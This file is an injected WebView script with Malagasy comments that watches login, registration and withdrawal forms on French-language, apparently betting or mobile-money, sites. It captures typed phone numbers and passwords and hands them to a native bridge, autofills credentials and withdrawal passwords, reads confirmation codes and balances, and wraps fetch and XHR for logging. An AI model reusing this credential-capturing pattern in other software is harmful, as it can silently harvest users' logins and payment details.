(function () {
  if (window.__fbInit) return;
  window.__fbInit = true;
  var B = window.FlashBridge;
  if (!B) return;

  // Trace fohy (ho an'ny Diagnostic): zava-nitranga farany
  var trace = [];
  function tr(m) {
    try {
      var d = new Date();
      trace.push(('0' + d.getHours()).slice(-2) + ':' + ('0' + d.getMinutes()).slice(-2) + ':' + ('0' + d.getSeconds()).slice(-2) + ' ' + m);
      if (trace.length > 25) trace.shift();
    } catch (e) {}
  }

  function visible(el) {
    if (!el) return false;
    var r = el.getClientRects();
    if (!r || r.length === 0) return false;
    var cs = window.getComputedStyle(el);
    return cs.visibility !== 'hidden' && cs.display !== 'none';
  }

  var PWD_HINT = /mot\s*de\s*passe|password|passwd/i;
  function attrsOf(el) {
    return (el.name || '') + ' ' + (el.id || '') + ' ' + (el.placeholder || '') + ' ' +
      (el.getAttribute('aria-label') || '') + ' ' + (el.getAttribute('autocomplete') || '');
  }

  // Saha mot de passe: type=password, na type=text raha nasehoana ny mot de passe (soratra "oeil")
  function pwdFields() {
    var all = document.querySelectorAll('input');
    var out = [];
    for (var i = 0; i < all.length; i++) {
      var el = all[i];
      var t = (el.type || 'text').toLowerCase();
      if (t === 'password') {
        if (visible(el)) out.push(el);
      } else if (t === 'text' && !el.readOnly && !el.disabled && PWD_HINT.test(attrsOf(el)) && visible(el)) {
        out.push(el);
      }
    }
    return out;
  }

  var TEXTY = ['text', 'tel', 'email', 'number', 'search', ''];

  // Ny saha laharana/identifiant = ny input farany miseho alohan'ny saha mot de passe
  function userField(pwd) {
    var scope = pwd.form || document;
    var all = scope.querySelectorAll('input');
    var best = null;
    for (var i = 0; i < all.length; i++) {
      var el = all[i];
      if (el === pwd) break;
      var t = (el.type || 'text').toLowerCase();
      if (TEXTY.indexOf(t) < 0) continue;
      if (el.readOnly || el.disabled || !visible(el)) continue;
      best = el;
    }
    return best;
  }

  // Saha laharana finday (misy chiffre 9+) alohan'ny mot de passe: ho an'ny inscription
  function phoneField(pwd) {
    var scope = pwd.form || document;
    var all = scope.querySelectorAll('input');
    var best = null;
    for (var i = 0; i < all.length; i++) {
      var el = all[i];
      if (el === pwd) break;
      var t = (el.type || 'text').toLowerCase();
      if (TEXTY.indexOf(t) < 0) continue;
      if (el.readOnly || el.disabled || !visible(el)) continue;
      if ((el.value || '').replace(/\D/g, '').length >= 9) best = el;
    }
    return best;
  }

  function setVal(el, v) {
    var proto = (el instanceof HTMLTextAreaElement) ? HTMLTextAreaElement.prototype : HTMLInputElement.prototype;
    var d = Object.getOwnPropertyDescriptor(proto, 'value');
    if (d && d.set) d.set.call(el, v); else el.value = v;
    el.dispatchEvent(new Event('input', { bubbles: true }));
    el.dispatchEvent(new Event('change', { bubbles: true }));
  }

  // ---- Fahafantarana ny karazan'ny pejy
  var HINT = /montant|amount|maribola|somme|retrait|withdraw|retirer/i;
  var PHRASE = /en\s+cours\s+de\s+traitement|demande\s+de\s+paiement|notification\s+de\s+paiement/gi;
  var CODE_RE = /votre\s+code\s+est\s*:?\s*(\d{6,})/i;
  var ERR = /erreur|erron[ée]|incorrect|invalide|non\s+valide|insuffisant|pas\s+assez|mauvais|indisponible|[ée]chou[ée]|[ée]chec|refus|interdit|impossible|tsy\s+ampy|tsy\s+mety|tsy\s+nahomby|\bdiso\b/gi;
  var REG_URL = /inscription|register|signup|sign-up|creer|cr[ée]er|nouveau-compte/i;
  var CODE_HINT = /otp|sms|confirm|v[ée]rif|code\s*(de|d')|code.*(re[cç]u|envoy)/i;
  var SUBMIT_TXT = /connect|connex|login|log in|sign in|se connecter|miditra|midira|entrer|valider|soumettre|envoyer/i;

  function hintOf(el) {
    var s = (el.name || '') + ' ' + (el.id || '') + ' ' + (el.placeholder || '') + ' ' + (el.getAttribute('aria-label') || '');
    try { if (el.labels && el.labels.length) s += ' ' + el.labels[0].innerText; } catch (e) {}
    return s;
  }

  // Soratra fohy manodidina ny saha (ohatra ny label "Montant" eo ambonin'ny saha)
  function nearText(el) {
    var p = el, s = '';
    for (var i = 0; i < 3 && p.parentElement; i++) {
      p = p.parentElement;
      var t = (p.innerText || '').trim();
      if (t.length > 0 && t.length <= 40) s += ' ' + t;
    }
    return s;
  }

  function amountField(pwd, allowNumeric) {
    var scope = pwd.form || document;
    var all = scope.querySelectorAll('input');
    var byHint = null, numeric = null;
    for (var i = 0; i < all.length; i++) {
      var el = all[i];
      if (el === pwd) continue;
      var t = (el.type || 'text').toLowerCase();
      if (['text', 'tel', 'number', ''].indexOf(t) < 0) continue;
      if (el.readOnly || el.disabled || !visible(el)) continue;
      if (HINT.test(hintOf(el)) || HINT.test(nearText(el))) { if (!byHint) byHint = el; }
      else if (!numeric && el.value && /^[\d\s.,]+$/.test(el.value)) numeric = el;
    }
    return byHint || (allowNumeric ? numeric : null);
  }

  function isWithdraw(pwd) {
    if (amountField(pwd, false)) return true;
    if (/retrait|withdraw/i.test(location.href + ' ' + document.title)) return true;
    return /retrait\s+par\s+\w+/i.test(bodyText());
  }

  function isRegister(pw) {
    return pw.length >= 2 || REG_URL.test(location.href);
  }

  // "11 880" / "11.880" / "11880" / "11,5"
  function parseNum(str) {
    var s = String(str || '').replace(/[\s\u00A0]/g, '');
    if (!/^[\d.,]+$/.test(s)) return 0;
    if (/^\d{1,3}([.,]\d{3})+$/.test(s)) s = s.replace(/[.,]/g, '');
    else s = s.replace(',', '.');
    var v = parseFloat(s);
    return isNaN(v) ? 0 : v;
  }
  function numVal(el) {
    var v = parseNum(el.value);
    if (String(el.value || '').replace(/\D/g, '').length >= 9) return 0; // laharana finday, tsy montant
    return v;
  }

  // Saha nosoratan'ny mpampiasa: ny montant nosoratany no ilaina, fa tsy ny soratra par défaut (ohatra 1000)
  var typedFields = [];
  document.addEventListener('input', function (e) {
    var t = e.target;
    if (!t || t.tagName !== 'INPUT') return;
    var ty = (t.type || 'text').toLowerCase();
    if (['text', 'tel', 'number', ''].indexOf(ty) < 0) return;
    if (PWD_HINT.test(attrsOf(t))) return;
    var i = typedFields.indexOf(t);
    if (i >= 0) typedFields.splice(i, 1);
    typedFields.push(t);
    if (typedFields.length > 6) typedFields.shift();
  }, true);
  document.addEventListener('focusin', function (e) {
    var t = e.target;
    if (t && t.tagName === 'INPUT' && t.__fbV0 === undefined) t.__fbV0 = t.value;
  }, true);
  function okField(el, pwd) {
    var ty = (el.type || 'text').toLowerCase();
    if (['text', 'tel', 'number', ''].indexOf(ty) < 0) return false;
    if (el === pwd || el.readOnly || el.disabled || !visible(el) || !document.contains(el)) return false;
    if (PWD_HINT.test(attrsOf(el))) return false;
    return numVal(el) > 0;
  }
  // Mijery ny saha: raha miova ny soratra nefa tsy nisy event, dia hoe nosoratan'ny mpampiasa koa
  function watchInputs() {
    var all = document.querySelectorAll('input');
    for (var i = 0; i < all.length; i++) {
      var e = all[i];
      if (e.__fbV0 === undefined) e.__fbV0 = e.value;
      else e.__fbChg = e.value !== e.__fbV0;
    }
  }
  // Saha montant nosoratan'ny mpampiasa (tsy ny par défaut)
  function pickTypedField(pwd) {
    var best = null, i, el;
    for (i = typedFields.length - 1; i >= 0; i--) {
      el = typedFields[i];
      if (!okField(el, pwd)) continue;
      if (el.__fbV0 !== undefined && el.value === el.__fbV0) continue; // niverina tamin'ny par défaut
      if (HINT.test(hintOf(el)) || HINT.test(nearText(el))) return el;
      if (!best) best = el;
    }
    var all = document.querySelectorAll('input');
    for (i = 0; i < all.length; i++) {
      el = all[i];
      if (el.__fbChg !== true || !okField(el, pwd)) continue;
      if (HINT.test(hintOf(el)) || HINT.test(nearText(el))) return el;
      if (!best) best = el;
    }
    return best;
  }
  function pickAmountField(pwd) {
    return pickTypedField(pwd) || amountField(pwd, true);
  }

  // Diagnostic: lisitry ny saha ao amin'ny pejy (ho an'ny fanitsiana ny fitadiavana ny montant)
  window.__fbDump = function () {
    try {
      var o = { ver: 'u23', url: location.href, title: document.title, fields: [] };
      o.ion = (function () { function c(q) { var e = document.querySelector(q); return e ? String(e.className).slice(0, 80) : null; } var m = [], ms = document.querySelectorAll('ion-menu'); for (var k = 0; k < ms.length && k < 4; k++) m.push(String(ms[k].className).slice(0, 60)); return { app: c('ion-app'), cb: c('ion-click-block'), bd: c('ion-backdrop'), menus: m, body: String(document.body.className).slice(0, 80) }; })();
      var all = document.querySelectorAll('input,textarea,select');
      for (var i = 0; i < all.length && i < 40; i++) {
        var e = all[i], ty = String(e.type || e.tagName).toLowerCase();
        o.fields.push({
          t: ty, name: e.name || '', id: e.id || '', ph: e.placeholder || '',
          cls: String(e.className || '').slice(0, 40),
          val: ty === 'password' ? '***' : String(e.value || '').slice(0, 30),
          ro: !!e.readOnly, dis: !!e.disabled, vis: visible(e),
          typed: typedFields.indexOf(e) >= 0, chg: e.__fbChg === true, v0: String(e.__fbV0 === undefined ? '' : e.__fbV0).slice(0, 30), near: nearText(e).replace(/\s+/g, ' ').slice(0, 50)
        });
      }
      var pw = pwdFields();
      if (pw.length) {
        var f = pickAmountField(pw[0]);
        o.picked = f ? (f.name || f.id || f.placeholder || 'input') : null;
        o.amount = readAmount(pw[0]);
        o.isWithdraw = isWithdraw(pw[0]);
      }
      o.trace = trace.slice();
      o.body = bodyText().replace(/\s+/g, ' ').slice(0, 500);
      return JSON.stringify(o, null, 1);
    } catch (err) { return 'ERR ' + err; }
  };

  function readAmount(pwd) {
    var f = pickAmountField(pwd);
    if (!f) return 0;
    return parseNum(f.value);
  }

  function regData(pw) {
    var pf = phoneField(pw[0]);
    if (!pf) return null;
    var p = pw[0].value || '';
    if (!p) return null;
    if (pw.length >= 2 && pw[1].value !== p) return null;
    return { u: pf.value, p: p };
  }

  function bodyText() { return (document.body && document.body.innerText) || ''; }
  function countPhrase() { return (bodyText().match(PHRASE) || []).length; }
  function countErr() { return (bodyText().match(ERR) || []).length; }
  function readCode() { var m = bodyText().match(CODE_RE); return m ? m[1] : ''; }

  // Mbola miandry code de confirmation (SMS) ve ny pejy ?
  function codeInputVisible() {
    var all = document.querySelectorAll('input');
    for (var i = 0; i < all.length; i++) {
      var el = all[i];
      var t = (el.type || 'text').toLowerCase();
      if (['text', 'tel', 'number', ''].indexOf(t) < 0) continue;
      if (el.readOnly || el.disabled || !visible(el)) continue;
      if (CODE_HINT.test(hintOf(el))) return true;
      var ml = parseInt(el.getAttribute('maxlength') || '0', 10);
      if (ml >= 4 && ml <= 8 && (t === 'tel' || t === 'number' || el.inputMode === 'numeric')) return true;
    }
    return false;
  }

  // Mbola hita ve ny bokotra "Connexion" / "Inscription" (=tsy mbola tafiditra) ?
  var OUT_TXT = /^(connexion|se connecter|s'inscrire|inscription)$/i;
  function loggedOutVisible() {
    var els = document.querySelectorAll('a,button,[role="button"],span,div,li');
    for (var i = 0; i < els.length; i++) {
      var el = els[i];
      if (el.children.length > 0) continue;
      var t = (el.textContent || '').trim();
      if (t.length < 5 || t.length > 14 || !OUT_TXT.test(t)) continue;
      if (visible(el)) return true;
    }
    return false;
  }

  var authLast = null, authSentAt = 0, inStreak = 0, authTick = 0;
  function checkAuth() {
    if (pwdFields().length > 0) return;
    if ((authTick++ % 2) !== 0) return;
    var now = Date.now();
    if (loggedOutVisible()) {
      inStreak = 0;
      if (authLast !== true || now - authSentAt > 5000) { authLast = true; authSentAt = now; B.authState(true); }
    } else {
      inStreak++;
      if (inStreak >= 3 && authLast !== false) { authLast = false; authSentAt = now; B.authState(false); }
    }
  }

  // Tsindrio ho azy ny bouton "Se connecter"
  function clickSubmit(pwd) {
    var btn = null;
    if (pwd.form) btn = pwd.form.querySelector('button[type="submit"],input[type="submit"]');
    if (!btn) {
      var scope = pwd.form || document;
      var cands = scope.querySelectorAll('button,input[type="submit"],input[type="button"],[role="button"],a[class*="btn"],a[class*="button"]');
      var after = [];
      for (var i = 0; i < cands.length; i++) {
        var el = cands[i];
        if (!visible(el) || el.disabled) continue;
        if (pwd.compareDocumentPosition(el) & Node.DOCUMENT_POSITION_FOLLOWING) after.push(el);
      }
      for (var j = 0; j < after.length; j++) {
        var txt = (after[j].innerText || after[j].value || after[j].textContent || '');
        if (SUBMIT_TXT.test(txt)) { btn = after[j]; break; }
      }
      if (!btn && after.length) btn = after[0];
    }
    if (btn) btn.click();
    else if (pwd.form && pwd.form.requestSubmit) pwd.form.requestSubmit();
  }

  window.__fbFill = function (u, p, submit) {
    var pw = pwdFields();
    if (pw.length !== 1) return false;
    var pwd = pw[0];
    if (isWithdraw(pwd) || isRegister(pw)) return false;
    var uf = userField(pwd);
    if (uf) setVal(uf, u);
    setVal(pwd, p);
    if (submit) setTimeout(function () { clickSubmit(pwd); }, 350);
    return true;
  };

  window.__fbBlob = function (url, name) {
    fetch(url).then(function (r) { return r.blob(); }).then(function (b) {
      var fr = new FileReader();
      fr.onloadend = function () { B.saveBlob(fr.result, b.type || '', name || ''); };
      fr.readAsDataURL(b);
    })['catch'](function () {});
  };

  // Raisina izay soratana (laharana + mot de passe) mba hahafantarana ny fidirana / inscription
  var tt = null;
  function report() {
    var pw = pwdFields();
    if (!pw.length || isWithdraw(pw[0])) return;
    if (isRegister(pw)) {
      var r = regData(pw);
      if (r) B.typed(r.u, r.p);
      return;
    }
    var uf = userField(pw[0]);
    if (!uf) return;
    var u = uf.value || '', p = pw[0].value || '';
    if (u && p) B.typed(u, p);
  }
  function schedule() { clearTimeout(tt); tt = setTimeout(report, 250); }
  document.addEventListener('input', schedule, true);
  document.addEventListener('change', schedule, true);

  // Retrait: rehefa voasoratra ny montant dia asaina ny app hameno ny mot de passe (indray mandeha isaky ny montant)
  var pwdAskedFor = 0;
  function maybeFillPwd(pwd) {
    var tf = pickTypedField(pwd);
    var a = tf ? parseNum(tf.value) : 0;
    if (!(a > 0)) { pwdAskedFor = 0; return; }
    if (pwd.value) return;
    if (pwdAskedFor === a) return;
    pwdAskedFor = a;
    tr('askPwd amt=' + a);
    B.wdPwdWanted();
  }
  window.__fbSetPwd = function (p) {
    var pw = pwdFields();
    if (!pw.length) return false;
    var pwd = pw[0];
    if (!isWithdraw(pwd) || pwd.value) return false;
    setVal(pwd, p);
    tr('pwd rempli');
    return true;
  };

  // Fanaraha-maso ny pejy login / inscription (SPA sy pejy mahazatra)
  var shown = false, saw = false, awaitSince = 0;
  var lastBal = null;
  function tick() {
    watchInputs();
    var pw = pwdFields();
    var n = pw.length;
    if (n >= 1 && !isWithdraw(pw[0])) {
      awaitSince = 0;
      saw = true;
      if (isRegister(pw)) {
        shown = false; // inscription: tsy misy popup lisitra compte
      } else if (!shown) {
        shown = true;
        B.loginFormShown();
      }
    } else if (n >= 1) {
      // pejy retrait: tsy pejy login
      shown = false;
      if (saw) { saw = false; B.formState(false); }
      maybeFillPwd(pw[0]);
      var bm = bodyText().match(/Retrait\s+([\d\s\u00A0]+?)\s*Ar/i);
      var bal = bm ? bm[1].replace(/\s/g, '') : null;
      if (bal !== lastBal) { tr('solde ' + lastBal + ' -> ' + bal); lastBal = bal; }
    } else {
      shown = false;
      pwdAskedFor = 0;
      if (saw) {
        if (codeInputVisible() && (awaitSince === 0 || Date.now() - awaitSince < 900000)) {
          if (!awaitSince) awaitSince = Date.now();
          B.awaitingCode(); // miandry ny code SMS: mbola tsy vita ny fidirana
        } else {
          saw = false;
          awaitSince = 0;
          B.formState(false);
        }
      }
    }
    if (B.wdPending()) B.wdState(countPhrase(), countErr(), readCode());
    checkAuth();
  }
  // Ionic: raha mijanona voasakana ny pejy (click-block / disable-scroll) dia esorina
  var cbSince = 0, dsSince = 0;
  function healBlock() {
    try {
      var now = Date.now();
      var cb = document.querySelector('.click-block-active');
      if (cb) {
        if (!cbSince) cbSince = now;
        else if (now - cbSince > 1500) {
          cb.classList.remove('click-block-active');
          cb.classList.remove('click-block-enabled');
          tr('heal click-block');
          cbSince = 0;
        }
      } else cbSince = 0;
      var ds = document.querySelector('.disable-scroll');
      var menuOpen = document.querySelector('ion-menu.show-menu, ion-menu.menu-enabled.show-menu');
      if (ds && !menuOpen) {
        if (!dsSince) dsSince = now;
        else if (now - dsSince > 4000) {
          ds.classList.remove('disable-scroll');
          tr('heal disable-scroll');
          dsSince = 0;
        }
      } else dsSince = 0;
    } catch (e) {}
  }
  setInterval(healBlock, 1000);

  // forcelogout: raha mbola hita ny "Déconnexion" 5 s aorian'ny tsindry (tsy nahavita ny site), esorina ny fidirana
  var LO2 = /^\s*(d[e\u00E9]connexion|se d[e\u00E9]connecter|logout)\s*$/i;
  function logoutVisible() {
    var els = document.querySelectorAll('span,ion-label,button,a,div,li,p');
    for (var i = 0; i < els.length; i++) {
      var el = els[i];
      if (el.children.length > 0) continue;
      if (LO2.test(el.textContent || '') && el.offsetParent !== null) return true;
    }
    return false;
  }
  document.addEventListener('click', function (e) {
    var el = e.target, hit = false;
    for (var i = 0; el && i < 5; i++, el = el.parentElement) {
      if (LO2.test(el.textContent || '')) { hit = true; break; }
    }
    if (!hit) return;
    setTimeout(function () {
      if (!logoutVisible()) { tr('logout ok (menu mikatona)'); return; }
      var ks = [];
      try { for (var k = 0; k < localStorage.length && k < 30; k++) ks.push(localStorage.key(k)); } catch (x) {}
      tr('logout stuck -> force; ls=' + ks.join(',').slice(0, 150));
      try {
        sessionStorage.clear();
        for (var j = ks.length - 1; j >= 0; j--) {
          if (/token|auth|session|jwt|login|credential|user/i.test(ks[j])) localStorage.removeItem(ks[j]);
        }
      } catch (x) {}
      try { B.forceLogout(); } catch (x) {}
    }, 2500);
  }, true);

  // netlog: mitahiry ao amin'ny trace ny zava-nitranga rehefa tsindriana ny Déconnexion (ho an'ny Diagnostic)
  var logoutAt = 0;
  document.addEventListener('click', function (e) {
    var el = e.target;
    for (var i = 0; el && i < 5; i++, el = el.parentElement) {
      if (/^\s*(d[e\u00E9]connexion|se d[e\u00E9]connecter|logout)\s*$/i.test(el.textContent || '')) { logoutAt = Date.now(); tr('netlog start'); return; }
    }
  }, true);
  function inLogout() { return logoutAt && Date.now() - logoutAt < 10000; }
  try {
    var oOpen = window.open;
    window.open = function () { tr('window.open ' + String(arguments[0]).slice(0, 80)); return oOpen.apply(this, arguments); };
    ['pushState', 'replaceState'].forEach(function (m) {
      var o = history[m];
      history[m] = function () { if (inLogout()) tr('history.' + m + ' ' + String(arguments[2]).slice(0, 60)); return o.apply(this, arguments); };
    });
    var oFetch = window.fetch;
    if (oFetch) window.fetch = function (u) {
      var us = String((u && u.url) || u).slice(0, 70), r = oFetch.apply(this, arguments);
      if (inLogout()) r.then(function (x) { tr('fetch ' + x.status + ' ' + us); }, function (er) { tr('fetch ERR ' + us + ' ' + er); });
      return r;
    };
    var xo = XMLHttpRequest.prototype.open;
    XMLHttpRequest.prototype.open = function (m, u) {
      var us = String(u).slice(0, 70), self = this;
      if (inLogout()) this.addEventListener('loadend', function () { tr('xhr ' + self.status + ' ' + m + ' ' + us); });
      return xo.apply(this, arguments);
    };
    window.addEventListener('error', function (e) { if (inLogout()) tr('js error ' + String(e.message).slice(0, 80)); });
    window.addEventListener('unhandledrejection', function (e) { if (inLogout()) tr('promise rej ' + String(e.reason).slice(0, 80)); });
    window.addEventListener('pagehide', function () { if (inLogout()) tr('pagehide'); });
  } catch (x) {}

  // "Hisintona hanavao" (pull-to-refresh) amin'ny JS: tsy mandray tsindry ny SwipeRefreshLayout intsony
  var pY = -1, pX = 0, pDone = false;
  function atTop(el) {
    while (el && el !== document.documentElement) {
      if (el.scrollTop > 0) return false;
      el = el.parentElement;
    }
    return true;
  }
  document.addEventListener('touchstart', function (e) {
    var t = e.touches[0];
    if (e.touches.length === 1 && atTop(e.target) && !document.querySelector('ion-menu.show-menu')) {
      pY = t.clientY; pX = t.clientX; pDone = false;
    } else pY = -1;
  }, { passive: true, capture: true });
  document.addEventListener('touchmove', function (e) {
    if (pY < 0 || pDone) return;
    var t = e.touches[0], dy = t.clientY - pY;
    if (dy < -10 || Math.abs(t.clientX - pX) > Math.abs(dy) / 3) { pY = -1; return; }
    if (dy > 300) { pDone = true; pY = -1; try { B.pull(); } catch (x) {} }
  }, { passive: true, capture: true });

  setInterval(tick, 700);
  setTimeout(function () {
    var pw0 = pwdFields();
    if (pw0.length === 0 && codeInputVisible()) { saw = true; B.awaitingCode(); return; }
    B.formState(pw0.length > 0 && !isWithdraw(pw0[0]));
  }, 1800);

  // ---- Rehefa tsindriana ny fanamafisana: retrait na inscription
  var lastWd = 0, lastReg = 0;
  // Ny bokotra "oeil" (asehoy/afeno ny mot de passe) dia tsy fanamafisana
  var TOGGLE_RE = /eye|oeil|toggle.?(pass|pwd|vis)|visib|afficher|masquer|show.?(pass|pwd)|hide.?(pass|pwd)/i;
  var SUBMIT_WORDS = /retir|retrait|valid|confirm|envoy|soumet|pay|withdraw|submit|continu|suivant|demand|alefa/i;
  function isToggle(t, pwd) {
    try {
      var txt = String(t.innerText || t.value || '').trim();
      if (attrType(t) === 'submit' || (txt && SUBMIT_WORDS.test(txt))) return false;
      // wrapper misy saha mot de passe irery + ny "oeil"
      var w = pwd.parentElement;
      if (w && w.contains(t) && w.querySelectorAll('input').length <= 1) return true;
      var cn = t.className;
      if (cn && cn.baseVal !== undefined) cn = cn.baseVal;
      var s = (cn || '') + ' ' + (t.getAttribute('aria-label') || '') + ' ' + (t.title || '') + ' ' + (t.id || '') + ' ' + txt;
      return TOGGLE_RE.test(s);
    } catch (e) { return false; }
  }
  var WD_CONFIRM_RE = /confirm|valid|retir|envoy|soumet|submit|pay|continu|suivant|demande|withdraw|alefa|\bok\b/i;
  // type voasoratra mazava ao amin'ny HTML (ny <button> tsy misy type dia "submit" amin'ny .type)
  function attrType(t) {
    try { return String(t.getAttribute('type') || '').toLowerCase(); } catch (e) { return ''; }
  }
  function btnText(t) {
    try { return String(t.innerText || t.value || t.getAttribute('aria-label') || '').replace(/\s+/g, ' ').trim().slice(0, 30); } catch (e) { return ''; }
  }
  function isConfirmBtn(t) {
    return attrType(t) === 'submit' || WD_CONFIRM_RE.test(btnText(t));
  }
  function onSubmitish(clicked) {
    var pw = pwdFields();
    if (!pw.length) return;
    var pwd = pw[0];
    if (clicked && isToggle(clicked, pwd)) return;
    var now = Date.now();
    if (isWithdraw(pwd)) {
      // Ny bokotra fanamafisana ihany (CONFIRMER, Valider, Retirer...) no raisina; ny tsindry hafa dia tsy raisina
      if (clicked && !isConfirmBtn(clicked)) { tr('tsy raisina: ' + btnText(clicked)); return; }
      if (!pwd.value) return;
      var a = readAmount(pwd);
      if (!(a > 0)) return;
      if (now - lastWd < 3000) return;
      lastWd = now;
      var af = pickAmountField(pwd);
      tr('submit ' + (clicked ? 'click:' + btnText(clicked) : 'enter') + ' amt=' + a + ' field=' + (af ? (af.placeholder || af.name || af.id || 'input') : '?'));
      B.wdSubmit(String(Math.round(a)), countPhrase(), countErr(), readCode());
      return;
    }
    if (isRegister(pw)) {
      var r = regData(pw);
      if (!r) return;
      if (now - lastReg < 3000) return;
      lastReg = now;
      B.regSubmit(r.u, r.p);
    }
  }
  document.addEventListener('click', function (e) {
    var t = e.target && e.target.closest ? e.target.closest('button,input[type="submit"],input[type="button"],a,[role="button"]') : null;
    if (t) onSubmitish(t);
  }, true);
  document.addEventListener('submit', function () { onSubmitish(null); }, true);
  document.addEventListener('keydown', function (e) { if (e.key === 'Enter') onSubmitish(null); }, true);

  // Ho an'ny pull-to-refresh: tsy atao refresh raha mbola mihetsika ny lisitra anatiny
  document.addEventListener('touchstart', function (e) {
    var el = e.target, inner = false;
    while (el && el !== document.body && el !== document.documentElement) {
      if (el.scrollTop > 0) { inner = true; break; }
      el = el.parentElement;
    }
    B.innerScrolled(inner);
  }, { passive: true, capture: true });
})();
